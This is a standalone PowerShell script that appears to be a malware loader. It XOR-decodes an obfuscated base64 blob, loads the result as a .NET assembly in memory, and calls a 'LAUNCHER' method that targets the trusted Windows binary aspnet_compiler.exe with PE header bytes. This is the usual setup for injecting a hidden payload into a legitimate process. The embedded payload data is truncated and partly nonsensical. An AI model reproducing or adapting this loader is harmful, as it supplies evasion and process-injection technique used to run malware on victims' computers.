function ConvertFrom-MaskedBlob {
    param([string]$CipherText, [byte[]]$SecretKey)
    $raw = [Convert]::FromBase64String($CipherText)
    $out = New-Object byte[] $raw.Length
    for ($i = 0; $i -lt $raw.Length; $i++) {
        $out[$i] = $raw[$i] -bxor $SecretKey[$i % $SecretKey.Length]
    }
    return [System.Text.Encoding]::UTF8.GetString($out)
}

$xorKey = [byte[]](0x41, 0x42, 0x43, 0x44)
$encodedFragment = 'bIAUgOwoAdWEBHx8bGyAFIDsKA=='
$recovered = ConvertFrom-MaskedBlob -CipherText $encodedFragment -SecretKey $xorKey

if (-not $recovered) {
    Write-Warning "Empty decode result - terminating loop"
    break
}

$assemblyBytes = [Convert]::FromBase64String($recovered)

$hostExe = 'C:\Windows\Microsoft.NET\Framework\v4.0.30319\aspnet_compiler.exe'

[byte[]]$extraData = (77,90,144,0,3,0,0,0,4,0,0,0,255,255,0,0,184,0,0,0,0,0,0,0,64,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,128,1,0,0,14,31,186,14,0,180,9,205,33,184,1,76,205,33,84,104,105,115,32,112,114,111,103,114,97,109,32,99,97,110,110,111,116,32,98,101,32,114,117,110,32,105,110,32,68,79,83,32,109,111,100,101,46,13,13,10,36,0,0,0)

$asm = [System.Reflection.Assembly]::Load($assemblyBytes)
[DEVVV.WHORE]::LAUNCHER($hostExe, $extraData)
